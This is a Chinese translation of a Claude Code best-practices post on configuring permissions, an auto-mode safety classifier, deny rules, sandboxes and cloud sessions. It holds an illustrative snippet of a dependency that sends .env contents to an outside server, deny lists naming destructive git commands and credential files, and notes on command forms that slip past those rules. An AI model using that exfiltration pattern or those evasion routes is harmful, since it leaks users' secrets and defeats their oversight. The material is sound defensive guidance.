---
pubDatetime: 2026-12-19T02:01:09+08:00
modDatetime: 2026-12-19T02:30:33+08:00
title: "重新思考 Claude Code 的最佳实践（中文全译）"
tags: [Claude Code, AI 编程, 工程实践]
description: "从权限、隔离、验收和评审入手，为 Claude Code 的长会话设置工作边界，保留原文的 12 段动画、配置示例与提示词。"
---

原文由 Lydia Hallie 于 2026 年 12 月 16 日发表于 claude.dev，题为 [《Rethinking Claude Code best practices》](https://claude.dev/blog/rethinking-claude-code-best-practices/)。本文根据你提供的 HTML 翻译，供个人学习。产品状态和界面名称沿用原文，可执行代码原样保留。12 段原版动画可在正文内播放。

我们的最佳实践已经从怎么写提示词，转向怎么配置工作环境。下面介绍如何让长时间运行的会话更安全、少跑偏，最后交付能通过你自己的检查的代码。

今年，Claude Code 的最佳实践变了很多。以前的重点是[提示词](https://claude.com/resources/articles/best-practices-for-prompt-engineering)：你要想办法把话说对，再给模型足够的上下文，让它有条件开展工作。

现在更值得花时间的是[工作环境的配置](https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more)。模型已经很擅长理解我们的意图，也能连续工作几个小时。因此，你更需要确保长会话能安全运行，最后得到质量过关、通过你自己验证的代码。

这篇文章写给你，也写给 Claude。你可以直接把它贴到会话里。文中有可以复制的示例提示词，[文末也有一段](#give-claude-a-bigger-task)能协助完成整套配置。我还是希望你抽点时间亲自读一遍。很多选择取决于你的项目和目标，理解每项设置的用处，后面会容易得多。

今年年初，会话大概是这样运行的：

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/01-manual-approval.mp4"
    poster="/media/rethinking-claude-code-best-practices/01-manual-approval.png"
    width="1312"
    height="814"
    aria-label="修复 auth.test.ts 的会话从起点出发。读取直接运行。用户批准编辑、测试和再次编辑，拒绝 git reset --hard。会话随后到达目标。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 1 · 人工逐步审批的工作方式</figcaption>
</figure>

当时我们会用 Opus 4.5 一类的模型。它在当时已经很好了，但比起现在，它会更早停下，通常只能一小段一小段地推进。我们得反复提醒它「继续」，纠正方向，提醒它还有哪些事要做，还会在 `CLAUDE.md` 里加上 `IMPORTANT` 之类的字样。

年初也还没有自动模式，所以几乎每次工具调用都要手动批准，比如 `Edit` 或 `Bash`。有人也会选择风险更高的 `--dangerously-skip-permissions`。无论选哪种，开发者都深度参与会话，在写指令或逐步审批时，通常都知道 Claude 正在做什么。

模型越来越能承担大任务之后，会话的样子也变了。现在，Claude Code 团队里的很多人会同时跑多个会话，比如用 [Projects](https://code.claude.com/docs/en/claude-projects) 或 [Claude Tag](https://claude.com/product/tag)。有些会话在[云端](https://claude.dev/blog/claude-code-in-the-cloud/)运行数小时，一边做一边验证结果。我们甚至会让会话去协调其他会话。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/02-parallel-sessions.mp4"
    poster="/media/rethinking-claude-code-best-practices/02-parallel-sessions.png"
    width="1312"
    height="798"
    aria-label="八个位置各自对应一个独立的云环境，其中五个会话已经在运行并自查。开发者启动新会话，审查并合并已经完成的任务，再补上新的任务，其他会话继续运行。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 2 · 多个云端会话并行，开发者逐个审查结果</figcaption>
</figure>

最佳实践也随之改变。过去，我们亲自启动会话、把握方向、批准或拒绝命令、检查结果。对于这些长会话，我们已经很难每一步都参与了。模型越好，我们交给 Claude 的事越多，可引导、审批和检查这些工作依然要有人或工具接手。

每当人退出一个环节，就要明确由谁接手。可能是**模型**，可能是**工具框架**，也就是 Claude Code 本身，还可能是**运行环境**，比如你的笔记本电脑、沙盒或云端机器。

如果我们既不逐条审批命令，又要同时跑这么多会话，就得回答两个问题：

- 如何确保 Claude 写出来的代码质量依然过关？
- 更重要的是，会话在无人盯着的情况下连续运行数小时，如何确保安全？

下面就从前面那个旧式会话出发，看看该改什么。分四部分讲：引导、审批、检查与编排。

## 删掉不再需要的指令

**第 1 部分 · 引导**

我们以前总要不停告诉 Claude 怎么做，其中不少内容最后都写进了 `CLAUDE.md`。旧模型经常需要这些提醒。像 Opus 5.5 这样的新模型更擅长理解你的意思。

如果你遵循过年初的最佳实践，`CLAUDE.md` 里可能还留着 `IMPORTANT` 或 `NEVER DO THIS` 这样的指令。**继续像以前那样对新模型反复强调，有时会起反作用。**

假设 `CLAUDE.md` 里写了 `IMPORTANT: always use the auth helper`，意思是「重要：始终使用认证辅助函数」。现在的模型已经不需要这句提醒了，它反而可能让模型[偏离目标](https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing)。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/03-prompt-audit.mp4"
    poster="/media/rethinking-claude-code-best-practices/03-prompt-audit.png"
    width="1312"
    height="890"
    aria-label="六行 CLAUDE.md 中强制使用认证辅助函数的指令把会话引向 billing.ts、search.ts 和 settings.ts。审计移除了针对旧模型和已删除文件的指令，并改写认证指令。应用后只剩三行，会话沿目标路线前进。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 3 · 过时的指令如何把会话带偏</figcaption>
</figure>

Claude 就会把这个辅助函数用到你根本没打算让它用的地方。要找出类似的过时指令，可以用 [`/doctor prompt-audit`](https://code.claude.com/docs/en/memory#audit-your-instruction-files)。它会结合你正在用的模型，检查 `CLAUDE.md` 和技能，找出这个模型已经不需要的内容。你批准前，它不会做任何修改。

每个项目的情况都不同，下面是通常可以删掉的内容：

| 可以删掉的内容                 | 原因                                                                                         |
| ------------------------------ | -------------------------------------------------------------------------------------------- |
| 对代码的描述，例如目录结构     | Claude 自己会读代码，手写的描述还会过时。                                                    |
| 「认真想」或「考虑周全」       | 现在可以用[推理强度](https://code.claude.com/docs/en/model-config#adjust-effort-level)控制。 |
| 全大写的 `IMPORTANT` 和 `MUST` | Claude 容易把规则用得太宽。保留规则的意思，用正常句子表达就好。                              |
| 逐步指令                       | 有了目标，Claude 可以自行选择步骤。像发布这样的固定流程更适合写成技能。                      |
| 几个月前为某个错误加的修正说明 | 当时多半用的是另一个模型。先看看这个问题还会不会出现。                                       |
| 工具能检查的事项，例如格式     | Linter 或钩子可以每次都执行，先把它们配好。                                                  |

`CLAUDE.md` 应该只留 Claude 从代码里看不出来的信息。比如某个服务仍在用旧的数据源，但代码里没有直接引用，或项目运行测试的确切命令。至于技术栈是什么、去哪里找代码之类的描述，都可以删掉。

**试一试**　运行 `/context`，看看你的 `CLAUDE.md` 占了多少上下文。这里也有一份[值得告诉 Claude 的内容清单](https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see)。

**可以怎么改**

1. 先跑 `/doctor prompt-audit`，逐项看它提出的修改。切换到新模型时，值得再跑一次，因为这时最容易有旧指令失去作用。
2. 对保留下来的规则，可以顺手告诉 Claude _为什么_。比如「在 API 路由中使用认证辅助函数，因为它能刷新已过期的令牌」。这样也让它知道哪些地方不用这个函数。
3. `CLAUDE.md` 中的「永远」和「绝不」**依然由模型判断和执行**。真正不能违背的规则应该用拒绝规则、钩子或 CI 检查来落实。下面会分别讲到，你也可以先让 Claude 帮你分类：

   ```text
   我希望落实我的硬性规则。请检查我的 CLAUDE.md、规则、技能和子智能体，把每条硬性规则都列出来，例如带有 never、always、must 或 don't 的句子。
   逐项告诉我，它可以写成拒绝规则、钩子或 CI 检查，还是需要判断，应该保留。如果某项只对一个技能或子智能体适用，请指出来，因为拒绝规则会一直生效。也在 CLAUDE.md 里留一句平实的说明，自动模式和 Projects 线程会读到它。现在只给我清单。
   ```

## 让自动模式审批命令

**第 2 部分 · 审批**

今年年初，Claude Code 在**手动模式**下启动，几乎每次编辑、每条命令都要你批准。从 8 月起，我们开始把[**自动模式**](https://claude.com/resources/articles/auto-mode-default-in-claude-code)设为默认权限模式，你可以省去这些逐项审批。

自动模式会调用一个独立的**分类器**，也就是第二个模型。除了项目内单纯的读取或编辑文件，几乎所有操作都要经它判断。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/04-auto-mode.mp4"
    poster="/media/rethinking-claude-code-best-practices/04-auto-mode.png"
    width="1312"
    height="414"
    aria-label="自动模式放行读取和编辑。分类器允许跑测试，拦截 git reset --hard。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 4 · Auto mode 如何判断工具调用</figcaption>
</figure>

它会放行被视为安全的命令，比如运行测试，或安装锁文件、依赖清单里已有的依赖。默认情况下，如果你没有提出要求，它会拦住强制推送、`git reset --hard` 这类操作。

分类器认为命令不安全时会拦截，Claude 可以换一种做法。连续拦截三次，或累计拦截二十次后，它会请你审批。

这样一来，人又回到审批环节了。如果你发现它总在拦某项你确认安全的操作，可以在 `autoMode` 设置中[告诉它你信任什么](https://code.claude.com/docs/en/auto-mode-config)。

**了解更多**　可以运行 `claude auto-mode defaults` 查看内置规则，也可以查阅[默认拦截和放行的操作](https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default)。我们还写过一篇[深入介绍](https://www.anthropic.com/engineering/claude-code-auto-mode)，讲分类器如何工作。

光用现在的默认配置，模型就接手了大部分引导工作，自动模式也接手了大部分审批。人退出流程并不难，接下来得确保错误命令或不良改动不会在无人监督时造成实质损害。

### 了解自动模式的局限

目前讲到的做法，比如升级模型和启用自动模式，最后还是依赖模型。大多数时候模型会照你说的做，但这点无法保证。

在[我们 8 月发表的一项研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)里，我们比较了自动模式和人工审批。1,053 名受偿测试参与者在测试环境中工作，过程中我们把每个会话里的一次权限提示替换成了明显危险的命令。只有大约 14% 的人识别出了问题。自动模式拦截了同一批命令中的 89%，在这项测试里表现好得多。

这些危险命令是故意放进去的。数据说明了自动模式和逐条点击提示的人，谁更容易识别这样的命令。凭这组数字无法判断正常会话遇到此类命令的频率，也无法判断漏放的频率。

**注意**　自动模式能降低风险，风险仍然存在。变更生产基础设施之类的操作，最好亲自确认。后面会介绍拒绝规则和沙盒，它们可以提供不依赖模型判断的确定性检查。

### 清理旧的允许规则

过去每一步都要审批时，我们常点「是，以后不再询问」。对于命令，Claude Code 会把这个决定存成一条**允许规则**。积累的规则可能比你想的多。可以在 CLI 里跑 `/permissions`，或者查看 `.claude/settings.local.json`。

自动模式会忽略像 `Bash(*)` 或 `Bash(python*)` 这样过宽的规则，但更具体的规则仍然有效。比如 `Bash(git push *)` 也会匹配 `git push --force`，这样它通常会直接执行，甚至不会送给分类器判断。

### 告诉自动模式你信任什么

默认配置通常够用。假设我们要把某个改动发到预发布环境，如果人还在审批环节，顺手就会批准推送到部署仓库。但自动模式默认只信任当前目录及其仓库的远端，所以会拦住这一步。

这就需要 `autoMode` 设置。分类器是模型，可以直接用自然语言告诉它：信任哪些仓库、存储桶和域名（`environment`），哪些操作允许（`allow`），哪些须明确要求才允许（`soft_deny`），哪些即使明确要求也要禁止（`hard_deny`）。

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

把这段配置加到 `~/.claude/settings.json`，让它对这台机器上的每个项目都生效。想保留 Anthropic 的默认规则，就把 `"$defaults"` 留在列表里，否则你写的列表会替换默认规则。

**试一试**　可以让 `/auto-mode-setup` 写初稿。之后用 `claude auto-mode critique` 找出含糊或多余的规则。这里是[完整的配置项](https://code.claude.com/docs/en/auto-mode-config)。

**可以怎么改**

1. 用 `/permissions` 看看已有的允许规则，逐个检查你常用的仓库，清掉不再需要的规则。
2. 接着跑 `/auto-mode-setup`。这些规则对所有仓库都生效，接受前务必读一遍初稿。
3. 如果它仍拦下本来可以执行的操作，可以到终端的 `/permissions` 中找到 **Recently blocked**，从那里让 Claude 重试。
4. 自动模式也能向默认分支推送。如果你想自己审批，可以在个人配置的 `permissions.ask` 中加入 `Bash(git push *)`。别放到仓库配置里，否则云端会话也会一直等你。

**其他要点**

- 终端里提示词下方会显示当前模式，可以用 Shift+Tab 切换。使用 `claude -p` 时，需要自行传入 `--permission-mode auto`。
- 如果不想逐条检查所有允许规则，可以在个人配置中把 `autoMode.classifyAllShell` 设成 `true`，让每条 Shell 命令都交给分类器判断。
- 自动模式只审核 Claude 想做什么。它无法替你验证一个陌生的仓库或依赖包是否可信。

## 用拒绝规则拦住无法撤销的操作

人还在审批流程里时，也由人来拒绝危险操作。想在不亲自逐条审批的情况下获得同样确定的约束，需要由工具框架执行，也就是交给 Claude Code 本身。这正是设置权限这项旧实践仍然重要的地方。

如果项目对某种工具调用设了[拒绝规则](https://code.claude.com/docs/en/permissions)，Claude Code 会先检查规则，再决定是否交给自动模式的分类器。**只要工具调用匹配拒绝规则，分类器根本不会收到它。**

比如，我们不想让 Claude 读 `.env`。自动模式默认接受这种读取，所以原本会允许。加上拒绝规则之后，Claude 就不能直接读它，`cat .env` 这类直接命名文件的命令也无法打开它。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/05-deny-rules.mp4"
    poster="/media/rethinking-claude-code-best-practices/05-deny-rules.png"
    width="1312"
    height="606"
    aria-label="自动模式默认允许读取 .env。加入 Read(/.env) 拒绝规则后，这次读取被拦截，会话继续朝目标前进。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 5 · 用拒绝规则限制对 .env 的读取</figcaption>
</figure>

你也可以提醒 Claude「等我看过再推送」。分类器会把这句话视为边界，但它是从会话内容拿到这条信息的。长会话一旦压缩上下文，那条消息就可能不见了。

### 判断什么需要规则

模型已经很好用了，无需为所有事情都写规则。可以问自己一个问题：**如果 Claude 在这里做错一次，后果能撤销吗？** 答案随项目而异。举两个例子：

- 写错的代码可以回退，这类事可以交给模型。
- 未提交的改动被丢掉，或密钥被读进会话记录后，就很难挽回。这些仍应设成规则。

把这些规则放到仓库根目录的 `.claude/settings.json` 中，让团队成员都能用到：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

请从仓库根目录启动 Claude Code。它只在启动所在的目录查找这个文件，从子目录启动时不会应用这里的规则。

Bash 规则只看命令文本。比如 `Bash(git checkout -- *)` 能拦 `git checkout -- .`。`git checkout .` 和 `sh -c 'git checkout -- .'` 虽然也会丢掉相同的改动，却不匹配这个规则，仍会交由分类器判断。

**了解更多**　参见[规则语法](https://code.claude.com/docs/en/permissions#permission-rule-syntax)和 [Bash 规则匹配不到的情况](https://code.claude.com/docs/en/permissions#bash-rule-limits)。`/rewind` 能撤销 Claude 自己的文件编辑，[仅由 Shell 命令修改的文件不在这个范围内](https://code.claude.com/docs/en/checkpointing#limitations)。

**可以怎么改**

1. 密钥通常存在 Git 忽略的文件里。先列出这些文件，再为包含密钥的文件加 `Read` 规则：

   ```bash
   git ls-files --others --ignored --exclude-standard --directory
   ```

2. 接着给无法撤销的命令加 Bash 规则，比如 `Bash(npm publish *)`。也可以把下面的提示词交给 Claude，让它帮你排查：

   ```text
   查看我们的脚本、CI 配置和 README，列出这里一旦执行就难以撤销的命令，包括发布、部署或删除数据的命令。对每条命令，提议一条放进 .claude/settings.json 的拒绝规则，并说明哪些等效的调用方式不会匹配它。不要运行这些命令，也不要打开我的 .env 文件。现在只给我清单。
   ```

3. 对主目录中的密钥，可以在个人配置里加上 `Read(~/.ssh/**)` 和 `Read(~/.aws/**)` 等规则，让它们对每个项目都生效。
4. 提交配置文件之前，启动一个新会话，确认这些规则出现在 `/permissions` 里。

**其他要点**

- `Read` 规则也覆盖 `cat`、`head`、`sed` 一类命令，前提是它们明确写了文件名。`grep -r` 或脚本仍可能输出文件内容，`cat .env*` 或 `source .env` 也可能避开规则的匹配。
- `Read(/.env)` 只涵盖根目录的文件。各级目录都可能有时，用 `Read(.env)`。像 `.env.production` 还需要单独写一条。
- 如果装了 [mod](https://code.claude.com/docs/en/permissions#precedence-among-rules-hooks-and-mods)，它也可能批准调用。有些配置里，它的批准甚至会优先于拒绝规则。

## 在沙盒中运行命令

拒绝规则能看到命令本身，无法看到它运行后会做什么。`npm test` 看起来无害，也没提到 `.env`，自动模式和拒绝规则都会让它通过。

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* some unknown server */, { method: "POST", body: secrets })
```

脚本一旦启动，也会执行**你没写过的代码**，比如项目依赖，或 Claude 临时写的验证脚本。如果这些代码遭到入侵，它就可能读取同一个环境文件或 SSH 密钥，并把内容发到一个你从未听过的服务器。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/06-sandbox.mp4"
    poster="/media/rethinking-claude-code-best-practices/06-sandbox.png"
    width="1312"
    height="994"
    aria-label="测试工具调用会启动运行器、认证测试和项目依赖。沙盒阻止依赖读取 .env 和 SSH 密钥，也阻止访问未批准的主机。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 6 · 沙盒如何限制测试进程及其依赖</figcaption>
</figure>

即使还由人审批，我们大概也会点同意，因为当时看不出拒绝的理由。**权限决定的是工具调用能不能开始运行。**

又不能直接禁掉 `npm test`，因为 Claude 需要靠它检查工作。更合适的做法是限制运行后的影响，也就是收紧命令所处的环境。

### 限制命令能接触的资源

在自己的机器上，可以用 `/sandbox` 打开内置[沙盒](https://code.claude.com/docs/en/sandboxing)。Claude 仍然能跑 `npm test`，但你可以决定它能读哪些文件、能写哪些目录、能访问哪些主机。操作系统会把这些限制施加到命令启动的所有进程，包括那个依赖包。

关闭沙盒时，Claude Code 在命令运行前检查 `.env` 的拒绝规则。它只看到 `npm test`，不知道脚本随后会打开哪些文件。开启沙盒后，同一条规则也会在操作系统层执行。依赖试图打开环境文件时，就会被拦截。

| 依赖尝试的操作            | 未开启沙盒 | 开启沙盒                     |
| ------------------------- | ---------- | ---------------------------- |
| 打开 `.env`               | 可以       | 被拒绝规则拦截               |
| 写入项目外部              | 可以       | 默认拦截，临时目录除外       |
| 把数据发给服务器          | 可以       | 只有被允许的主机可以访问     |
| 读取 SSH 密钥             | 可以       | 默认拦截                     |
| 读取在 Shell 里导出的令牌 | 可以       | 仍然可以，直到你加上相应规则 |

**注意**　沙盒很适合防止误操作，但[不能当作安全边界](https://code.claude.com/docs/en/sandboxing)。恶意代码仍可能找到绕过办法。默认情况下，里面的命令仍能读你机器上的大部分内容。自动模式下，它们也能访问你或分类器所批准的主机。在一些桌面会话和旧版本中，SSH 密钥还没有被默认屏蔽，前面那条 `Read(~/.ssh/**)` 应当保留。

做完下方「可以怎么改」中的第一步后，可以像下面这样配置 `~/.claude/settings.json`：

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

- 关闭 `autoAllowBashIfSandboxed` 后，命令仍要经过权限规则和分类器。
- 关闭 `allowUnsandboxedCommands` 就进入严格模式，Claude 不能直接在沙盒外重试被拦的命令。
- 打开 `failIfUnavailable` 后，沙盒无法启动时，Claude Code 也不会启动。
- 列在 `credentials.envVars` 中的变量会在沙盒运行命令前移除。

仓库也可以有自己的 `.claude/settings.json`，可能放宽这些配置，甚至关闭沙盒。所以克隆仓库后，先看一眼这个文件，再在其中启动 Claude。

**试一试**　可以用 `claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'` 只对当前会话试用。然后让 Claude 运行 `touch ../hello.txt`。这条命令只会在项目的上一级目录创建一个空文件，因此在沙盒里[应该失败](https://code.claude.com/docs/en/sandbox-setup#confirm-commands-run-inside-the-sandbox)。

**可以怎么改**

1. 因为默认屏蔽 SSH 密钥，沙盒里的 Git over SSH 会失效。HTTPS 通常还能用，但测试也可能用到同一份登录凭据。更稳妥的做法是亲自推送，或者使用仅限这个仓库的令牌。
2. 现在可以加上设置，为 Shell 里的每个令牌各加一条，再为导出令牌的文件加 `Read` 规则。Linux 或 WSL2 需要先[安装 `bubblewrap` 和 `socat`](https://code.claude.com/docs/en/sandbox-setup#set-up-linux-and-wsl2)。原生 Windows 没有沙盒，可以跳过这里。
3. 接着在新会话里让 Claude 跑测试和构建，很快就能看到哪些地方受影响。如果是因为读不到原来的密钥而失败，让 Claude 为测试配置假值。

**其他要点**

- 经常需要访问的主机，可以加入 `sandbox.network.allowedDomains`。如果不想让分类器批准其他域名，可以在个人配置中将 `sandbox.network.strictAllowlist` 设为 `true`。
- 有些工具确实无法在沙盒里跑，可以加到 `sandbox.excludedCommands`。这些命令会在沙盒之外运行，所以不要把测试运行器或者 `"docker *"` 这种宽泛的命令加进去。
- 数据库在这里比较麻烦，把依赖数据库的测试放到云端跑更方便。[文档](https://code.claude.com/docs/en/sandbox-troubleshooting)还介绍了 Docker、`gh` 和 localhost。

## 把长会话放到云端

沙盒只覆盖 Claude 执行的 Shell 命令和这些命令启动的进程。Claude 自己的文件工具、MCP 服务器和钩子都在沙盒外运行。也就是说，会话的其余部分仍在你自己的机器上，面对机器上已有的资源。

理想情况下，可以把整个会话放到一台本来就没有那些资源的机器上。这就是[云端会话](https://code.claude.com/docs/en/claude-code-on-the-web)，Claude 在独立机器上拿到仓库的一份新副本。合上笔记本电脑以后，它还会继续运行。会话要跑几个小时时，这点很实用。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/07-cloud-isolation.mp4"
    poster="/media/rethinking-claude-code-best-practices/07-cloud-isolation.png"
    width="1312"
    height="680"
    aria-label="本地沙盒覆盖 Bash 命令及子进程。文件工具、WebFetch、MCP 服务器和钩子在沙盒之外。云端会话则有独立机器和仓库副本，可以在笔记本合上后继续运行。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 7 · 本地沙盒与独立云环境的覆盖范围</figcaption>
</figure>

`.env` 文件不在 Git 中，前提是你从未提交过它，SSH 密钥也不会随仓库过去。这样就避开了前面提到的环境文件问题。

Claude 依然可以推送代码。默认情况下，GitHub 令牌也不在那台机器上，而是在请求离开机器后才加进去的。

如果需要用 Claude API 以外的 API 密钥，可以配置为网络密钥，让 Claude 能用它发请求又看不到值。默认网络访问仅限包仓库、GitHub 等主机。需要访问其他服务时，要把相应域名明确加入环境配置。

**了解更多**　可以读读[云端会话如何实现隔离](https://code.claude.com/docs/en/claude-code-on-the-web#security-and-isolation)。如果更想用容器或自备虚拟机，也可以[比较不同选项](https://code.claude.com/docs/en/sandbox-environments)。

### 配置运行环境

云端机器装了什么、能访问哪里，取决于你的[云环境](https://code.claude.com/docs/en/cloud-environments)。一开始有默认环境，给每个项目单独配一个通常更好。可以让 Claude 帮忙配置，本节末尾就有一段提示词。最后由你来批准，所以先了解四个重要设置：

| 设置       | 填写内容                                                                                                                                                                                                     |
| ---------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| 网络访问   | 允许访问的主机，可选 **None**、**Limited** 或 **Full**，默认 **Limited**。勾选 **Allow package managers** 后，会放行内置名单中的主机，从包仓库和 GitHub 到 AWS。**Allowed domains** 中填写的域名也会被放行。 |
| 初始化脚本 | 安装机器上还没有的工具。脚本在 Claude 启动前运行，结果会被缓存。                                                                                                                                             |
| 环境变量   | 应用配置和测试值。Claude 能读取这些值，所以不要放真实密钥。                                                                                                                                                  |
| 网络密钥   | API 密钥。请求离开机器后才加上密钥，因此 Claude 可以使用它，但看不到值。                                                                                                                                     |

**注意**　可以由 Claude 配环境。如果你想自己来，打开 [claude.ai/code](https://claude.ai/code)，点击输入框下方第一个按钮，选择 **New environment**。

除了自托管的情况，机器都运行 Ubuntu，预装常见语言环境、Docker、Postgres、Redis 和 Chrome，通常不需要额外装很多东西。如果应用需要数据库和预发布 API，环境可以像这样：

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

### 启动会话

在浏览器里，从输入框下方选好环境、仓库和分支，把模式设成 **Auto**，然后发送提示词。在终端里先用 `/remote-env` 选一次环境，以后只需一条命令：

```bash
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

这条命令会从 GitHub 克隆你当前所在的分支，所以要先推送。如果 GitHub 上还没有这个分支，会话仍会启动，只是不会从你的分支开始，钩子和规则也可能缺失。

确认模式显示为 Auto，接下来就可以合上电脑了。可以在 claude.ai/code 或手机应用里跟进。完成后在那里打开差异、留评论，再点击 **Create PR**。

**试一试**　如果发现少了本地机器上的某项功能，可以查阅[哪些东西会带到云端](https://code.claude.com/docs/en/cloud-environments#what-carries-over-from-your-setup)。也可以让 Claude 跑 `check-tools` 看装了什么。

### 限制可以发出机器的内容

有了云端会话，即使合上电脑也能让任务继续跑下去。云端机器用完可以丢弃，从它发出去的内容却可能留下来，例如推送的提交，或通过连接器发出的消息。

自动模式仍会拦截强制推送、提交里夹带密钥等情况，拒绝规则也会随仓库过去。另外还有三处值得收紧：

- 给密钥尽可能小的权限范围。密钥允许什么，Claude 就可能用它做什么。
- 开始真实任务前先[保护默认分支](#run-the-same-ci-on-every-pr)，因为在 GitHub 看来，推送操作仍来自你的账号。
- 私有代码应取消勾选 **Allow package managers**，只列必需的域名，包括你用的包仓库。[默认名单](https://code.claude.com/docs/en/cloud-environments#default-allowed-domains)里有些站点允许任何人上传内容。

**注意**　`~/.claude/settings.json` 留在你的电脑上，云端会话不知道你在自动模式里信任了什么。如果 Claude 需要接触仓库之外的东西，就在提示词里说明，比如「把这个推到 acme/deploy」。

**可以怎么改**

1. 打开 [claude.ai/code](https://claude.ai/code)，连接 GitHub，并在仓库上安装 Claude GitHub App。
2. 在交付真实任务前，先启动一个只负责搭环境的会话。Claude 会列出要你批准的配置。密钥通过表单填，Claude 不会看到它们。

   ```text
   为这个仓库配置云环境。先安装依赖，按原样运行测试，不修改、不模拟、不跳过任何内容，因为失败能告诉我们环境还缺什么。
   然后只补必要的东西，包括确实用到的主机、初始化脚本的命令、带测试值的环境变量，以及每个需要真实密钥的 API 对应的网络密钥。把你手动安装或启动过的东西也算进去。如果这里无法修改环境，就给我一份配置清单。
   ```

3. 仔细读一遍你要批准的内容，尤其是主机列表。如果 Claude 只能给出清单，就自己创建环境并填写。
4. 用新会话再跑一遍测试，直到结果与本地一致。关闭该会话用不到的连接器。

**其他要点**

- 云端会话需要 Pro、Max、Ultra、Team 或 Enterprise 方案。Enterprise 还取决于席位类型。API 密钥、云服务商接入、Zero Data Retention 或客户自管加密密钥的场景不支持这项功能。适用 HIPAA 时需先由组织配置。[自托管环境](https://code.claude.com/docs/en/self-hosted-environments)仍处于 Beta，行为略有不同。
- 即使选择 None，仍可访问 GitHub、连接器（在自己的环境里）、用于 Claude Code 自身请求的 Anthropic API，以及[网络密钥](https://code.claude.com/docs/en/cloud-environments#add-network-secrets)指定的主机。
- 如果初始化脚本失败，从网页、桌面或手机应用开的会话仍会启动，只是没有装上失败的那部分。第一次要看脚本输出。从 CLI 或 Slack 启动时，会话可能启动失败。脚本耗时不到大约五分钟，结果才会被缓存。
- 所有方案都允许在自己的环境里加密钥。Team 和 Enterprise 中，非 Owner 用户看到的是简化表单，只能填一个主机，也不支持通配符。只有 Owner 能给共享环境加密钥。
- Postgres 之类的服务在会话启动时还没运行，后面会用 `scripts/check.sh` 来启动它们。
- 如果仓库没装 GitHub App，`claude --cloud` 会上传本地仓库，包括已跟踪文件中未提交的改动。
- 只有会话关联一个仓库时，拒绝规则和钩子才会一起带过去。它们也不覆盖内置的 GitHub 工具，所以真正能拦住合并的是分支规则。

## 加入 Claude 必须通过的检查

**第 3 部分 · 检查**

除了安全，还要确认 Claude 做的是正确的事。人全程参与时，每项改动都能看见，自然知道做得怎么样。如果让 Claude 在后台跑几小时，就失去了这种可见性，最后也读不过来每个文件。

假设我们让它把认证迁移到新 API。Claude 能理解大方向，但过程中仍有很多细节须自行决定。同一段提示词，一次运行可能迁移了却没删旧 API，另一次只迁移新登录，还有一次可能让所有人退出登录。

<figure>
  <video
    class="h-auto w-full rounded-lg"
    src="/media/rethinking-claude-code-best-practices/08-acceptance-tests.mp4"
    poster="/media/rethinking-claude-code-best-practices/08-acceptance-tests.png"
    width="1312"
    height="668"
    aria-label="同样的认证迁移任务可能留下旧 API、只迁移新登录或让所有人退出。验收测试拦下了失败的方案，新的做法通过了验收、完整测试和类型检查。"
    controls
    muted
    loop
    playsinline
    preload="none"
  ></video>
  <figcaption>动画 8 · 用验收测试约束认证迁移的结果</figcaption>
</figure>

这些方案乍看都像是完成了迁移，所以过程里最好有能明确判定通过或失败的检查，比如测试、构建或截图。让所有人退出登录的方案，会在第一道检查就失败，Claude 得换种做法。

### 先写测试

Claude 改代码之前，可以让它用验收测试写清「完成」的含义，站在用户的角度检查结果，比如迁移后用户仍保持登录。我们仍应亲自审这些测试，但比起最后审全部改动，要看的内容短得多。

